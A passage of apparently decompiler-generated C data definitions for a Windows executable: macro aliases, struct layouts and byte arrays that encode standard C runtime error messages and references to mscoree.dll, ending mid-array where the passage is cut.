#define byte_40fd3c data_40e1b0.byte_40fd3c
#define byte_40fd48 data_40e1b0.byte_40fd48
#define byte_40fd54 data_40e1b0.byte_40fd54
#define byte_40fd60 data_40e1b0.byte_40fd60
#define byte_40fd6c data_40e1b0.byte_40fd6c
#define byte_40fd78 data_40e1b0.byte_40fd78
#define byte_40fd84 data_40e1b0.byte_40fd84
#define byte_40fd90 data_40e1b0.byte_40fd90
#define byte_40fd9c data_40e1b0.byte_40fd9c
#define byte_40fda8 data_40e1b0.byte_40fda8
#define byte_40fdb4 data_40e1b0.byte_40fdb4
#define byte_40fdc0 data_40e1b0.byte_40fdc0
#define byte_40fdcc data_40e1b0.byte_40fdcc
#define byte_40fdd8 data_40e1b0.byte_40fdd8
#define byte_40fde4 data_40e1b0.byte_40fde4
#define byte_40fdf0 data_40e1b0.byte_40fdf0
#define byte_40fdfc data_40e1b0.byte_40fdfc
#define byte_40fe08 data_40e1b0.byte_40fe08
#define byte_40fe14 data_40e1b0.byte_40fe14
#define byte_40fe20 data_40e1b0.byte_40fe20
#define byte_40fe2c data_40e1b0.byte_40fe2c
#define byte_40fe38 data_40e1b0.byte_40fe38
#define byte_40fe44 data_40e1b0.byte_40fe44
#define byte_40fe50 data_40e1b0.byte_40fe50
#define byte_40fe5c data_40e1b0.byte_40fe5c
#define byte_40fe68 data_40e1b0.byte_40fe68
#define byte_40fe74 data_40e1b0.byte_40fe74
#define byte_40fe8c data_40e1b0.byte_40fe8c
#define byte_40fe98 data_40e1b0.byte_40fe98
#define byte_40fea4 data_40e1b0.byte_40fea4
#define byte_40feb0 data_40e1b0.byte_40feb0
#define byte_40febc data_40e1b0.byte_40febc
#define byte_40fec8 data_40e1b0.byte_40fec8
#define byte_40fed4 data_40e1b0.byte_40fed4
#define byte_40fee0 data_40e1b0.byte_40fee0
#define byte_40feec data_40e1b0.byte_40feec
#define byte_40fef8 data_40e1b0.byte_40fef8
#define byte_40ff04 data_40e1b0.byte_40ff04
#define byte_40ff10 data_40e1b0.byte_40ff10
#define byte_40ff1c data_40e1b0.byte_40ff1c
#define byte_40ff28 data_40e1b0.byte_40ff28
#define byte_40ff34 data_40e1b0.byte_40ff34
#define byte_40ff40 data_40e1b0.byte_40ff40
#define byte_40ff58 data_40e1b0.byte_40ff58
#define byte_40ff64 data_40e1b0.byte_40ff64
#define byte_40ff70 data_40e1b0.byte_40ff70
#define byte_40ff7c data_40e1b0.byte_40ff7c
#define byte_40ff88 data_40e1b0.byte_40ff88
#define byte_40ff94 data_40e1b0.byte_40ff94
#define byte_40ffa0 data_40e1b0.byte_40ffa0
#define byte_40ffac data_40e1b0.byte_40ffac
#define byte_40ffb8 data_40e1b0.byte_40ffb8
#define byte_40ffc4 data_40e1b0.byte_40ffc4
#define byte_40ffd0 data_40e1b0.byte_40ffd0
#define byte_40ffdc data_40e1b0.byte_40ffdc
#define byte_40ffe8 data_40e1b0.byte_40ffe8
#define byte_40fff4 data_40e1b0.byte_40fff4
#define byte_410004 data_40e1b0.byte_410004
#define byte_410014 data_40e1b0.byte_410014
#define byte_410024 data_40e1b0.byte_410024
#define byte_410034 data_40e1b0.byte_410034
#define byte_410040 data_40e1b0.byte_410040
#define byte_41004c data_40e1b0.byte_41004c
#define byte_410058 data_40e1b0.byte_410058
#define byte_410064 data_40e1b0.byte_410064
#define byte_410070 data_40e1b0.byte_410070
#define byte_41007c data_40e1b0.byte_41007c
#define byte_410088 data_40e1b0.byte_410088
#define byte_410094 data_40e1b0.byte_410094
#define byte_4100a0 data_40e1b0.byte_4100a0
#define byte_4100ac data_40e1b0.byte_4100ac
#define byte_4100b8 data_40e1b0.byte_4100b8
#define byte_4100d0 data_40e1b0.byte_4100d0
#define byte_4100dc data_40e1b0.byte_4100dc
#define byte_4100f4 data_40e1b0.byte_4100f4
#define byte_410100 data_40e1b0.byte_410100
#define byte_41010c data_40e1b0.byte_41010c
#define byte_410124 data_40e1b0.byte_410124
#define byte_410134 data_40e1b0.byte_410134
#define byte_410140 data_40e1b0.byte_410140
#define byte_41014c data_40e1b0.byte_41014c
#define byte_410158 data_40e1b0.byte_410158
#define byte_410164 data_40e1b0.byte_410164
#define byte_410170 data_40e1b0.byte_410170
#define byte_41017c data_40e1b0.byte_41017c
#define byte_410194 data_40e1b0.byte_410194
#define byte_4101a0 data_40e1b0.byte_4101a0
#define byte_4101b0 data_40e1b0.byte_4101b0
#define byte_4101bc data_40e1b0.byte_4101bc
#define byte_4101c8 data_40e1b0.byte_4101c8
#define byte_4101d4 data_40e1b0.byte_4101d4
#define byte_4101e0 data_40e1b0.byte_4101e0
#define byte_4101ec data_40e1b0.byte_4101ec
#define byte_4101f8 data_40e1b0.byte_4101f8
#define byte_410204 data_40e1b0.byte_410204
#define byte_410214 data_40e1b0.byte_410214
#define byte_410220 data_40e1b0.byte_410220
#define byte_41022c data_40e1b0.byte_41022c
#define byte_410238 data_40e1b0.byte_410238
#define byte_410244 data_40e1b0.byte_410244
#define byte_410250 data_40e1b0.byte_410250
#define byte_41025c data_40e1b0.byte_41025c
#define byte_410274 data_40e1b0.byte_410274
#define byte_410284 data_40e1b0.byte_410284
#define byte_410290 data_40e1b0.byte_410290
#define byte_41029c data_40e1b0.byte_41029c
#define byte_4102a8 data_40e1b0.byte_4102a8
#define byte_4102b4 data_40e1b0.byte_4102b4
#define byte_4102cc data_40e1b0.byte_4102cc
#define byte_4102dc data_40e1b0.byte_4102dc
#define byte_4102e8 data_40e1b0.byte_4102e8
#define byte_4102f4 data_40e1b0.byte_4102f4
#define byte_410300 data_40e1b0.byte_410300
#define byte_410318 data_40e1b0.byte_410318
#define byte_410328 data_40e1b0.byte_410328
#define byte_410334 data_40e1b0.byte_410334
#define byte_410340 data_40e1b0.byte_410340
#define byte_41034c data_40e1b0.byte_41034c
#define byte_41035c data_40e1b0.byte_41035c
#define byte_410368 data_40e1b0.byte_410368
#define byte_410374 data_40e1b0.byte_410374
#define byte_410380 data_40e1b0.byte_410380
#define byte_410390 data_40e1b0.byte_410390
#define byte_41039c data_40e1b0.byte_41039c
#define byte_4103a8 data_40e1b0.byte_4103a8
#define byte_4103b4 data_40e1b0.byte_4103b4
#define byte_4103c0 data_40e1b0.byte_4103c0
#define byte_4103cc data_40e1b0.byte_4103cc
#define byte_4103d8 data_40e1b0.byte_4103d8
#define byte_4103e4 data_40e1b0.byte_4103e4
#define byte_4103f0 data_40e1b0.byte_4103f0
#define byte_4103fc data_40e1b0.byte_4103fc
#define byte_410408 data_40e1b0.byte_410408
#define byte_410414 data_40e1b0.byte_410414
#define byte_410420 data_40e1b0.byte_410420
#define byte_41042c data_40e1b0.byte_41042c
#define byte_410438 data_40e1b0.byte_410438
#define byte_410444 data_40e1b0.byte_410444
#define byte_410450 data_40e1b0.byte_410450
#define byte_41045c data_40e1b0.byte_41045c
#define byte_410468 data_40e1b0.byte_410468
#define byte_410474 data_40e1b0.byte_410474
#define byte_410480 data_40e1b0.byte_410480
#define byte_41048c data_40e1b0.byte_41048c
#define byte_410498 data_40e1b0.byte_410498
#define byte_4104a8 data_40e1b0.byte_4104a8
#define byte_4104b0 data_40e1b0.byte_4104b0
#define byte_4104bc data_40e1b0.byte_4104bc
#define byte_4104c8 data_40e1b0.byte_4104c8
#define byte_4104d4 data_40e1b0.byte_4104d4
#define byte_4104e0 data_40e1b0.byte_4104e0
#define byte_4104ec data_40e1b0.byte_4104ec
#define byte_4104f8 data_40e1b0.byte_4104f8
#define byte_410504 data_40e1b0.byte_410504
#define byte_410510 data_40e1b0.byte_410510
#define byte_41051c data_40e1b0.byte_41051c
#define byte_410528 data_40e1b0.byte_410528
#define byte_410534 data_40e1b0.byte_410534
#define byte_410540 data_40e1b0.byte_410540
#define byte_41054c data_40e1b0.byte_41054c
#define byte_410558 data_40e1b0.byte_410558
#define byte_410564 data_40e1b0.byte_410564
#define byte_410570 data_40e1b0.byte_410570
#define byte_41057c data_40e1b0.byte_41057c
#define byte_410594 data_40e1b0.byte_410594
#define byte_4105ac data_40e1b0.byte_4105ac
#define byte_4105b8 data_40e1b0.byte_4105b8
#define byte_4105c4 data_40e1b0.byte_4105c4
#define byte_4105d0 data_40e1b0.byte_4105d0
#define byte_4105e8 data_40e1b0.byte_4105e8
#define byte_4105f4 data_40e1b0.byte_4105f4
#define byte_410600 data_40e1b0.byte_410600
#define byte_41060c data_40e1b0.byte_41060c
#define byte_410618 data_40e1b0.byte_410618
#define byte_410624 data_40e1b0.byte_410624
#define byte_410630 data_40e1b0.byte_410630
#define byte_41063c data_40e1b0.byte_41063c
#define byte_410648 data_40e1b0.byte_410648
#define byte_410654 data_40e1b0.byte_410654
#define byte_410664 data_40e1b0.byte_410664
#define byte_410670 data_40e1b0.byte_410670
#define byte_41067c data_40e1b0.byte_41067c
#define byte_410688 data_40e1b0.byte_410688
#define byte_410694 data_40e1b0.byte_410694
#define byte_4106a0 data_40e1b0.byte_4106a0
#define byte_4106ac data_40e1b0.byte_4106ac
#define byte_4106b8 data_40e1b0.byte_4106b8
#define byte_4106c4 data_40e1b0.byte_4106c4
#define byte_4106d0 data_40e1b0.byte_4106d0
#define byte_4106dc data_40e1b0.byte_4106dc
#define byte_4106e8 data_40e1b0.byte_4106e8
#define byte_4106f4 data_40e1b0.byte_4106f4
#define byte_410700 data_40e1b0.byte_410700
#define byte_41070c data_40e1b0.byte_41070c
#define byte_410718 data_40e1b0.byte_410718
#define byte_410724 data_40e1b0.byte_410724
#define byte_410730 data_40e1b0.byte_410730
#define byte_41073c data_40e1b0.byte_41073c
#define byte_410748 data_40e1b0.byte_410748
#define byte_410754 data_40e1b0.byte_410754
#define byte_410760 data_40e1b0.byte_410760
#define byte_41076c data_40e1b0.byte_41076c
#define byte_410778 data_40e1b0.byte_410778
#define byte_410784 data_40e1b0.byte_410784
#define byte_410790 data_40e1b0.byte_410790
#define byte_41079c data_40e1b0.byte_41079c
#define byte_4107a8 data_40e1b0.byte_4107a8
#define byte_4107b4 data_40e1b0.byte_4107b4
#define byte_4107c0 data_40e1b0.byte_4107c0
#define byte_4107cc data_40e1b0.byte_4107cc
#define byte_4107d8 data_40e1b0.byte_4107d8
#define byte_4107e4 data_40e1b0.byte_4107e4
#define byte_4107f0 data_40e1b0.byte_4107f0
#define byte_4107fc data_40e1b0.byte_4107fc
#define byte_410808 data_40e1b0.byte_410808
#define byte_410814 data_40e1b0.byte_410814
#define byte_410820 data_40e1b0.byte_410820
#define byte_41082c data_40e1b0.byte_41082c
#define byte_410838 data_40e1b0.byte_410838
#define byte_410844 data_40e1b0.byte_410844
#define byte_410850 data_40e1b0.byte_410850
#define byte_41085c data_40e1b0.byte_41085c
#define byte_410868 data_40e1b0.byte_410868
#define byte_410874 data_40e1b0.byte_410874
#define byte_410880 data_40e1b0.byte_410880
#define byte_41088c data_40e1b0.byte_41088c
#define byte_410898 data_40e1b0.byte_410898
#define byte_4108a4 data_40e1b0.byte_4108a4
#define byte_4108b0 data_40e1b0.byte_4108b0
#define byte_4108bc data_40e1b0.byte_4108bc
#define byte_4108c8 data_40e1b0.byte_4108c8
#define byte_4108d4 data_40e1b0.byte_4108d4
#define byte_4108e0 data_40e1b0.byte_4108e0
#define byte_4108ec data_40e1b0.byte_4108ec
#define byte_4108f8 data_40e1b0.byte_4108f8
#define byte_410904 data_40e1b0.byte_410904
#define byte_410910 data_40e1b0.byte_410910
#define byte_41091c data_40e1b0.byte_41091c
#define byte_410928 data_40e1b0.byte_410928
#define byte_410934 data_40e1b0.byte_410934
#define byte_410944 data_40e1b0.byte_410944
#define byte_410950 data_40e1b0.byte_410950
#define byte_41095c data_40e1b0.byte_41095c
#define byte_410968 data_40e1b0.byte_410968
#define byte_410974 data_40e1b0.byte_410974
#define byte_410980 data_40e1b0.byte_410980
#define byte_41098c data_40e1b0.byte_41098c
#define byte_410998 data_40e1b0.byte_410998
#define byte_4109a4 data_40e1b0.byte_4109a4
#define byte_4109b0 data_40e1b0.byte_4109b0
#define byte_4109bc data_40e1b0.byte_4109bc
#define byte_4109c8 data_40e1b0.byte_4109c8
#define byte_4109d4 data_40e1b0.byte_4109d4
#define byte_4109e0 data_40e1b0.byte_4109e0
#define byte_4109ec data_40e1b0.byte_4109ec
#define byte_4109f8 data_40e1b0.byte_4109f8
#define byte_410a04 data_40e1b0.byte_410a04
#define byte_410a10 data_40e1b0.byte_410a10
#define byte_410a1c data_40e1b0.byte_410a1c
#define byte_410a28 data_40e1b0.byte_410a28
#define byte_410a34 data_40e1b0.byte_410a34
#define byte_410a40 data_40e1b0.byte_410a40
#define byte_410a50 data_40e1b0.byte_410a50
#define byte_410a60 data_40e1b0.byte_410a60
#define byte_410a70 data_40e1b0.byte_410a70
#define byte_410a7c data_40e1b0.byte_410a7c
#define byte_410a88 data_40e1b0.byte_410a88
#define byte_410a94 data_40e1b0.byte_410a94
#define byte_410aa0 data_40e1b0.byte_410aa0
#define byte_410aac data_40e1b0.byte_410aac
#define byte_410ab8 data_40e1b0.byte_410ab8
#define byte_410ac4 data_40e1b0.byte_410ac4
#define byte_410ad0 data_40e1b0.byte_410ad0
#define byte_410ae0 data_40e1b0.byte_410ae0
#define byte_410af0 data_40e1b0.byte_410af0
#define byte_410b00 data_40e1b0.byte_410b00
#define byte_410b10 data_40e1b0.byte_410b10
#define byte_410b20 data_40e1b0.byte_410b20
#define byte_410b30 data_40e1b0.byte_410b30
#define byte_410b3c data_40e1b0.byte_410b3c
#define byte_410b54 data_40e1b0.byte_410b54
#define byte_410b6c data_40e1b0.byte_410b6c
#define byte_410b84 data_40e1b0.byte_410b84
#define byte_410b9c data_40e1b0.byte_410b9c
#define byte_410ba8 data_40e1b0.byte_410ba8
#define byte_410bb4 data_40e1b0.byte_410bb4
#define byte_410bc0 data_40e1b0.byte_410bc0
#define byte_410bd0 data_40e1b0.byte_410bd0
#define byte_410bdc data_40e1b0.byte_410bdc
#define byte_410be8 data_40e1b0.byte_410be8
#define byte_410bf4 data_40e1b0.byte_410bf4
#define byte_410c00 data_40e1b0.byte_410c00
#define byte_410c0c data_40e1b0.byte_410c0c
#define byte_410c18 data_40e1b0.byte_410c18
#define byte_410c24 data_40e1b0.byte_410c24
#define byte_410c30 data_40e1b0.byte_410c30
#define byte_410c48 data_40e1b0.byte_410c48
#define byte_410c60 data_40e1b0.byte_410c60
#define byte_410c6c data_40e1b0.byte_410c6c
#define byte_410c78 data_40e1b0.byte_410c78
#define byte_410c88 data_40e1b0.byte_410c88
#define byte_410c98 data_40e1b0.byte_410c98
#define byte_410ca4 data_40e1b0.byte_410ca4
#define byte_410cb0 data_40e1b0.byte_410cb0
#define byte_410cbc data_40e1b0.byte_410cbc
#define byte_410cc8 data_40e1b0.byte_410cc8
#define byte_410cd4 data_40e1b0.byte_410cd4
#define byte_410e28 data_40e1b0.byte_410e28
struct data_412000 { // next to each other, as in the program
  unsigned int DAT_412000_w[94]; // its end is not proven
  void *more_412178[674];
  unsigned __int8 byte_412c00[36]; // its end is not proven
  void *more_412c24[55];
  void *off_412d00[10]; // its end is not proven
  unsigned __int8 more_412d28[8];
  void *more_412d30[8];
  unsigned __int8 byte_412d50[4]; // its end is not proven
  void *more_412d54[231];
};
extern struct data_412000 data_412000;
#define unk_412000 (*(unsigned __int8 (*)[376])data_412000.DAT_412000_w)
#define byte_412c00 data_412000.byte_412c00
#define off_412d00 data_412000.off_412d00
#define byte_412d50 data_412000.byte_412d50
struct data_413e4c { // next to each other, as in the program
  unsigned __int8 byte_413e4c[4]; // its end is not proven
  unsigned __int8 byte_413e50[240]; // its end is not proven
  unsigned __int8 byte_413f40[4108]; // its end is not proven
};
extern struct data_413e4c data_413e4c;
#define byte_413e4c data_413e4c.byte_413e4c
#define byte_413e50 data_413e4c.byte_413e50
#define byte_413f40 data_413e4c.byte_413f40
struct data_40d168 data_40d168 = {
  {40, 0, 110, 0, 117, 0, 108, 0, 108, 0, 41, 0, 0, 0, 0, 0, 6, 0, 0, 6, 0, 1, 0, 0, 16, 0, 3, 6, 0, 6, 2, 16, 4, 69, 69, 69, 5, 5, 5, 5, 5, 53, 
  48, 0, 80, 0, 0, 0, 0, 40, 32, 56, 80, 88, 7, 8, 0, 55, 48, 48, 87, 80, 7, 0, 0, 32, 32, 8, 0, 0, 0, 0, 8, 96, 104, 96, 96, 96, 96, 0, 0, 
  120, 112, 120, 120, 120, 120, 8, 7, 8, 0, 0, 7, 0, 8, 8, 8, 0, 0, 8, 0, 8, 0, 7, 8, 0, 0, 0, 0, 0, 0, 0, 5, 0, 0, 192, 11, 0, 0, 0, 0, 0, 0, 
  0, 29, 0, 0, 192, 4, 0, 0, 0, 0, 0, 0, 0, 150, 0, 0, 192, 4, 0, 0, 0, 0, 0, 0, 0, 141, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 142, 0, 0, 192, 8, 
  0, 0, 0, 0, 0, 0, 0, 143, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 144, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 145, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 
  146, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 147, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 180, 2, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 181, 2, 0, 192, 8, 0, 
  0, 0, 0, 0, 0, 0, 12, 0, 0, 0, 144, 0, 0, 0, 3, 0, 0, 0, 9, 0, 0, 0, 109, 0, 115, 0, 99, 0, 111, 0, 114, 0, 101, 0, 101, 0, 46, 0, 100, 0, 
  108, 0, 108, 0, 0, 0, 67, 111, 114, 69, 120, 105, 116, 80, 114, 111, 99, 101, 115, 115, 0, 0, 2},
  {(char *)&byte_40d168 + 496, (void *)0x8ULL, (char *)&byte_40d168 + 592, (void *)0x9ULL, (void *)&byte_40d410, (void *)0xaULL, 
  (void *)&byte_40d468, (void *)0x10ULL, (void *)&byte_40d4b0, (void *)0x11ULL, (void *)&byte_40d508, (void *)0x12ULL, (void *)&byte_40d568, 
  (void *)0x13ULL, (void *)&byte_40d5b0, (void *)0x18ULL, (void *)&byte_40d608, (void *)0x19ULL, (void *)&byte_40d678, (void *)0x1aULL, 
  (void *)&byte_40d6c8, (void *)0x1bULL, (void *)&byte_40d738, (void *)0x1cULL, (void *)&byte_40d7a8, (void *)0x1eULL, (void *)&byte_40d7f4, 
  (void *)0x1fULL, (void *)&byte_40d838, (void *)0x20ULL, (void *)&byte_40d900, (void *)0x21ULL, (void *)&byte_40d968, (void *)0x22ULL, 
  (void *)&byte_40db58, (void *)0x78ULL, (void *)&byte_40dbc0, (void *)0x79ULL, (void *)&byte_40dbe0, (void *)0x7aULL, (void *)&byte_40dbfc, 
  (void *)0xfcULL, (void *)&byte_40dc18, (void *)0xffULL, (void *)&byte_40dc20, (void *)0x360052ULL, (void *)0x300030ULL, (void *)0xd0032ULL, 
  (void *)0x2d000aULL, (void *)0x660020ULL, (void *)0x6f006cULL, (void *)0x740061ULL, (void *)0x6e0069ULL, (void *)0x200067ULL, 
  (void *)0x6f0070ULL, (void *)0x6e0069ULL, (void *)0x200074ULL, (void *)0x750073ULL, (void *)0x700070ULL, (void *)0x72006fULL, 
  (void *)0x200074ULL, (void *)0x6f006eULL, (void *)0x200074ULL, (void *)0x6f006cULL, (void *)0x640061ULL, (void *)0x640065ULL, 
  (void *)0xa000dULL, 0, 0, (void *)0x360052ULL, (void *)0x300030ULL, (void *)0xd0038ULL, (void *)0x2d000aULL, (void *)0x6e0020ULL, 
  (void *)0x74006fULL, (void *)0x650020ULL, (void *)0x6f006eULL, (void *)0x670075ULL, (void *)0x200068ULL, (void *)0x700073ULL, 
  (void *)0x630061ULL, (void *)0x200065ULL, (void *)0x6f0066ULL, (void *)0x200072ULL, (void *)0x720061ULL, (void *)0x750067ULL, 
  (void *)0x65006dULL, (void *)0x74006eULL, (void *)0xd0073ULL, (void *)0xaULL},
  {82, 0, 54, 0, 48, 0, 48, 0, 57, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 101, 0, 110, 0, 118, 0, 105, 0, 114, 0, 111, 0, 110, 0, 
  109, 0, 101, 0, 110, 0, 116, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 48, 0, 13, 0, 10, 0, 45, 0, 32, 0, 97, 0, 98, 0, 111, 0, 114, 0, 116, 0, 40, 0, 41, 0, 32, 0, 104, 0, 97, 0, 115, 
  0, 32, 0, 98, 0, 101, 0, 101, 0, 110, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 54, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 116, 0, 104, 0, 114, 0, 101, 0, 97, 0, 100, 0, 32, 0, 100, 
  0, 97, 0, 116, 0, 97, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 55, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 101, 0, 120, 0, 112, 0, 101, 0, 99, 0, 116, 0, 101, 0, 100, 0, 
  32, 0, 109, 0, 117, 0, 108, 0, 116, 0, 105, 0, 116, 0, 104, 0, 114, 0, 101, 0, 97, 0, 100, 0, 32, 0, 108, 0, 111, 0, 99, 0, 107, 0, 32, 0, 
  101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 101, 0, 120, 0, 112, 0, 101, 0, 99, 0, 116, 0, 101, 0, 100, 0, 
  32, 0, 104, 0, 101, 0, 97, 0, 112, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 57, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 97, 0, 98, 0, 108, 0, 101, 0, 32, 0, 116, 0, 111, 0, 32, 0, 
  111, 0, 112, 0, 101, 0, 110, 0, 32, 0, 99, 0, 111, 0, 110, 0, 115, 0, 111, 0, 108, 0, 101, 0, 32, 0, 100, 0, 101, 0, 118, 0, 105, 0, 99, 0, 
  101, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 52, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 95, 0, 111, 0, 110, 0, 101, 0, 120, 0, 105, 0, 116, 0, 47, 
  0, 97, 0, 116, 0, 101, 0, 120, 0, 105, 0, 116, 0, 32, 0, 116, 0, 97, 0, 98, 0, 108, 0, 101, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 53, 0, 13, 0, 10, 0, 45, 0, 32, 0, 112, 0, 117, 0, 114, 0, 101, 0, 32, 0, 118, 0, 105, 0, 114, 0, 116, 0, 117, 0, 
  97, 0, 108, 0, 32, 0, 102, 0, 117, 0, 110, 0, 99, 0, 116, 0, 105, 0, 111, 0, 110, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 54, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 115, 0, 116, 0, 100, 0, 105, 0, 111, 0, 32, 0, 105, 0, 
  110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 55, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 108, 0, 111, 0, 119, 0, 105, 0, 111, 0, 32, 0, 105, 0, 
  110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 97, 0, 98, 0, 108, 0, 101, 0, 32, 0, 116, 0, 111, 0, 32, 0, 
  105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 32, 0, 104, 0, 101, 0, 97, 0, 112, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 48, 0, 13, 0, 10, 0, 45, 0, 32, 0, 67, 0, 82, 0, 84, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 105, 0, 110, 0, 
  105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 49, 0, 13, 0, 10, 0, 45, 0, 32, 0, 65, 0, 116, 0, 116, 0, 101, 0, 109, 0, 112, 0, 116, 0, 32, 0, 116, 0, 111, 0, 
  32, 0, 105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 32, 0, 116, 0, 104, 0, 101, 0, 32, 0, 67, 0, 82, 0, 84, 
  0, 32, 0, 109, 0, 111, 0, 114, 0, 101, 0, 32, 0, 116, 0, 104, 0, 97, 0, 110, 0, 32, 0, 111, 0, 110, 0, 99, 0, 101, 0, 46, 0, 10, 0, 84, 0, 
  104, 0, 105, 0, 115, 0, 32, 0, 105, 0, 110, 0, 100, 0, 105, 0, 99, 0, 97, 0, 116, 0, 101, 0, 115, 0, 32, 0, 97, 0, 32, 0, 98, 0, 117, 0, 103, 
  0, 32, 0, 105, 0, 110, 0, 32, 0, 121, 0, 111, 0, 117, 0, 114, 0, 32, 0, 97, 0, 112, 0, 112, 0, 108, 0, 105, 0, 99, 0, 97, 0, 116, 0, 105, 0, 
  111, 0, 110, 0, 46, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 50, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 108, 0, 111, 0, 99, 0, 97, 0, 108, 0, 101, 0, 32, 0, 105, 
  0, 110, 0, 102, 0, 111, 0, 114, 0, 109, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 51, 0, 13, 0, 10, 0, 45, 0, 32, 0, 65, 0, 116, 0, 116, 0, 101, 0, 109, 0, 112, 0, 116, 0, 32, 0, 116, 0, 111, 0, 
  32, 0, 117, 0, 115, 0, 101, 0, 32, 0, 77, 0, 83, 0, 73, 0, 76, 0, 32, 0, 99, 0, 111, 0, 100, 0, 101, 0, 32, 0, 102, 0, 114, 0, 111, 0, 109, 
  0, 32, 0, 116, 0, 104, 0, 105, 0, 115, 0, 32, 0, 97, 0, 115, 0, 115, 0, 101, 0, 109, 0, 98, 0, 108, 0, 121, 0, 32, 0, 100, 0, 117, 0, 114, 0, 
  105, 0, 110, 0, 103, 0, 32, 0, 110, 0, 97, 0, 116, 0, 105, 0, 118, 0, 101, 0, 32, 0, 99, 0, 111, 0, 100, 0, 101, 0, 32, 0, 105, 0, 110, 0, 
  105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 10, 0, 84, 0, 104, 0, 105, 0, 115, 0, 32, 0, 
  105, 0, 110, 0, 100, 0, 105, 0, 99, 0, 97, 0, 116, 0, 101, 0, 115, 0, 32, 0, 97, 0, 32, 0, 98, 0, 117, 0, 103, 0, 32, 0, 105, 0, 110, 0, 32, 
  0, 121, 0, 111, 0, 117, 0, 114, 0, 32, 0, 97, 0, 112, 0, 112, 0, 108, 0, 105, 0, 99, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 46, 0, 32, 0, 
  73, 0, 116, 0, 32, 0, 105, 0, 115, 0, 32, 0, 109, 0, 111, 0, 115, 0, 116, 0, 32, 0, 108, 0, 105, 0, 107, 0, 101, 0, 108, 0, 121, 0, 32, 0, 
  116, 0, 104, 0, 101, 0, 32, 0, 114, 0, 101, 0, 115, 0, 117, 0, 108, 0, 116, 0, 32, 0, 111, 0, 102, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 
